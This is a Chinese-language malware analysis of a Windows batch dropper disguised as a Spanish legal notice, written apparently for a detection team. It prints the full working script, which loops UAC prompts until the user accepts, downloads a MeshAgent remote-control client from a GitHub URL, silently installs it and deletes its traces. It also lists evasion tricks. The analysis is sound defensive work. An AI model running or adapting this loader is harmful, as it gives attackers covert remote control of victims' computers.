# [sample] Windows MeshAgent（07e26317）西语司法传票诱饵批处理死循环 UAC 强逼提权与 GitHub 直拉远控样本剖析

* **攻击类型**：高危权限诱导 · Windows 批处理死循环 UAC 提权轰炸与开源/商业 RMM 远程控制工具滥用（`MeshAgent`）
* **活跃时间与地区**：首次捕获日期 `2026-11-04`（来源：MalwareBazaar 在野样本）· 文件名采用西班牙语司法文书诱饵（`Aviso_Prejuridico`），具体涉案地区分布与受害感染规模未在单包档案中披露
* **涉事软件与样本**：伪装文件名 `Aviso_Prejuridico_938735688726911219401174197697440752879.bat`（`1,140` 字节）；滥用远程管理软件 `MeshAgent`（MeshCentral）；关联恶意家族 `MeshAgent-RMM-Abuse`；载荷托管地址 `hxxps://github[.]com/roxanachacon1980/archibaldos/raw/refs/heads/main/meshagent64-Clients[.]exe`（已去活）；临时脚本路径 `%TEMP%\mesh_work.ps1` 与 `%TEMP%\mesh_installer.exe`；SHA-256 `07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558`（本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/MeshAgent-RMM-Abuse_07e263175332_07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/MeshAgent-RMM-Abuse_07e26317533211e8.bat`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：西语司法传票命名伪装与投递接触

* **行为序列与强迫交互**：
  1. 攻击者将 1,140 字节的 Windows 批处理加载器命名为 `Aviso_Prejuridico_938735688726911219401174197697440752879.bat`（西班牙语意为“诉前司法通知”），借助司法催告或涉诉核查主题向目标投递并诱导双击运行。
  2. 批处理脚本本身为纯命令行逻辑，未内置用户可见的图形界面或中文/西语正文诱骗弹窗，社交工程诱饵主要承载于文件名与投递邮件上下文（与常见技术协助/公文核查引导目标在 Windows 端启动远程接管的诱骗入口同源）。
* **真实诱骗原话 / 界面文案**：

> **【样本投递文件名诱饵】**
> * `"Aviso_Prejuridico_938735688726911219401174197697440752879.bat"`（诉前司法通知_938735688726911219401174197697440752879.bat）

*(注：投递邮件正文及脚本内部无其他硬编码诱骗话术。)*

![阶段 1 实景（机制参照）：Windows 远程协助与带外支持诱导场景参考（图中展示 Windows Quick Assist 窗口“Get help”，提示“Let someone you trust view your screen or take control of your PC.”并提供安全码输入流程，用于参照以技术协助或文书核验名义引导受害者配合启动远程控制的行为入口）](../../assets/samples/windows/ref_lab_win_remote_assist_step1_code.png)

#### 阶段 2：释放临时 PowerShell 脚本并探测管理员权限

* **行为序列与强迫交互**：
  1. 受害者运行 `.bat` 后，脚本关闭回显（`@echo off`）并在 `%TEMP%\mesh_work.ps1` 写入一段用于强制启用 TLS 1.2、下载并静默安装远控客户端的 PowerShell 脚本。
  2. 随后脚本进入 `:try_elevate` 标签，执行 `net session >nul 2>&1` 检测当前进程是否已具备管理员权限；若已提权则跳转至 `:run_direct` 直接执行临时脚本。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（此阶段为后台静默写入临时脚本与权限探测，无前端诱骗文案）。

#### 阶段 3：死循环 UAC 弹窗轰炸强逼用户点击授权

* **行为序列与强迫交互**：
  1. 若 `net session` 检测未获管理员权限，脚本立即启动隐藏窗口的 PowerShell 进程（`-NoProfile -WindowStyle Hidden`），以 `Start-Process powershell ... -Verb RunAs -Wait` 触发 Windows 用户账户控制（UAC）提权确认框。
  2. 脚本在外部通过 `try { ... exit 0 } catch { exit 1 }` 捕获提权异常，并在批处理中紧跟 `if %errorlevel% neq 0 goto :try_elevate` 形成无限回跳死循环。
  3. 只要受害者在 UAC 弹窗中点击「No」拒绝或取消授权，批处理会立即重新弹出下一轮 UAC 提权请求，持续施压制造弹窗疲劳直至用户点击「Yes」放行。
* **真实诱骗原话 / 界面文案**：样本批处理未向系统 UAC 框注入自定义说明文本；触发后的系统原生安全桌面确认界面呈现未知发布者黄色警示框（如下参照图所示）。

![阶段 3 实景（机制参照）：Windows 11 安全桌面未知发布者 UAC 提权确认框（图中展示 Windows 11 User Account Control 黄色警告横幅询问“Do you want to allow this app from an unknown publisher to make changes to your device?”，标注“Publisher: Unknown”与 Yes / No 按钮；本样本通过死循环 -Verb RunAs 反复弹出此类提权框迫使受害者放行）](../../assets/samples/windows/ref_official_win11_uac_unsigned_warning.png)

#### 阶段 4：GitHub Raw 直拉 MeshAgent 并静默注册系统级远控

* **行为序列与强迫交互**：
  1. 一旦用户放行 UAC，提权后的 `%TEMP%\mesh_work.ps1` 通过 `Invoke-WebRequest -Uri 'https://github.com/roxanachacon1980/archibaldos/raw/refs/heads/main/meshagent64-Clients.exe' -OutFile $t -UseBasicParsing` 从 GitHub 托管仓库直接拉取预配置的 `MeshAgent` 可执行文件至 `%TEMP%\mesh_installer.exe`。
  2. 随后脚本调用 `Start-Process $t -ArgumentList '-fullinstall' -Wait` 以静默完全安装参数注册 `MeshAgent` 后台服务，实现系统级持久驻留与远程桌面接管。
  3. 安装完成后，脚本删除 `%TEMP%\mesh_installer.exe` 与 `%TEMP%\mesh_work.ps1` 清理落地痕迹，使终端在攻击者的 MeshCentral 远控端上线。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

![阶段 4 实景（机制参照）：商业/开源 RMM 远程运维接管控制台机制参照（图中为 SimpleHelp 技师端控制台实景，左侧设备树与中部会话详情展示终端上线后的远程控制、屏幕共享与文件传输能力，用于参照 MeshAgent 完成 -fullinstall 后在攻击者控制端实现的同序列接管效果，非本样本专属控制面板）](../../assets/samples/windows/official_rmm_simplehelp_ui.png)

---

### 真实样本静态逆向与代码对抗特征

* **载体结构与纯文本源码**：
  * 解包实样 `07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558.bat` 为 24 行明文批处理脚本（`1,140` 字节），全部执行链均以明文呈现：

```bat
@echo off
setlocal

(
    echo [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    echo $t = Join-Path $env:TEMP 'mesh_installer.exe'
    echo Remove-Item $t -ErrorAction SilentlyContinue
    echo Invoke-WebRequest -Uri 'https://github.com/roxanachacon1980/archibaldos/raw/refs/heads/main/meshagent64-Clients.exe' -OutFile $t -UseBasicParsing
    echo if ^(Test-Path $t^) { Start-Process $t -ArgumentList '-fullinstall' -Wait }
    echo Remove-Item $t -ErrorAction SilentlyContinue
    echo Remove-Item ^(Join-Path $env:TEMP 'mesh_work.ps1'^) -ErrorAction SilentlyContinue
) > "%TEMP%\mesh_work.ps1"

:try_elevate
net session >nul 2>&1
if %errorlevel% equ 0 goto :run_direct

powershell -NoProfile -WindowStyle Hidden -Command "try { Start-Process powershell -ArgumentList @('-NoProfile','-WindowStyle','Hidden','-ExecutionPolicy','Bypass','-File','%TEMP%\mesh_work.ps1') -Verb RunAs -Wait; exit 0 } catch { exit 1 }"
if %errorlevel% neq 0 goto :try_elevate
exit /b 0

:run_direct
powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "%TEMP%\mesh_work.ps1"
exit /b
```

* **强迫提权与规避特征**：
  * **UAC 拒绝重试死循环**：利用 `net session` 检测权限，未获管理员权限时通过 `-Verb RunAs` 重复拉起提权请求，失败即由 `if %errorlevel% neq 0 goto :try_elevate` 无限循环重试。
  * **隐蔽窗口与策略绕过**：调用 PowerShell 时同时附加 `-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass`，隐藏命令行执行窗口并绕过本地脚本执行策略限制。
  * **白名单代码托管渠道投递**：通过 `github.com` Raw 链接直接拉取预编译 `meshagent64-Clients.exe` 并自动清理 `%TEMP%` 临时文件，规避传统自建 C2 域名信誉拦截。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本篇为 MalwareBazaar 在野样本单包实测逆向归档）
* **真实下载样本**：
  * MalwareBazaar 样本检索（SHA-256：`07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558`）：[bazaar.abuse.ch/sample/07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558/](https://bazaar.abuse.ch/sample/07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558/)
  * 样本总库归档（原始加密归档）：[MeshAgent-RMM-Abuse_07e263175332_07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558.zip](file:///c:/my_huawei/端安全检测智能体/样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/raw_archives/MeshAgent-RMM-Abuse_07e263175332_07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558.zip)
  * 样本总库归档（解包载荷）：[MeshAgent-RMM-Abuse_07e26317533211e8.bat](file:///c:/my_huawei/端安全检测智能体/样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Windows/malicious_samples/payloads/MeshAgent-RMM-Abuse_07e26317533211e8.bat)
  * 调研语料本地路径：[07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558.bat](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/07e26317533211e8/07e26317533211e85f78739b643423dd65f4b589e701c4b855378c743fa82558.bat)
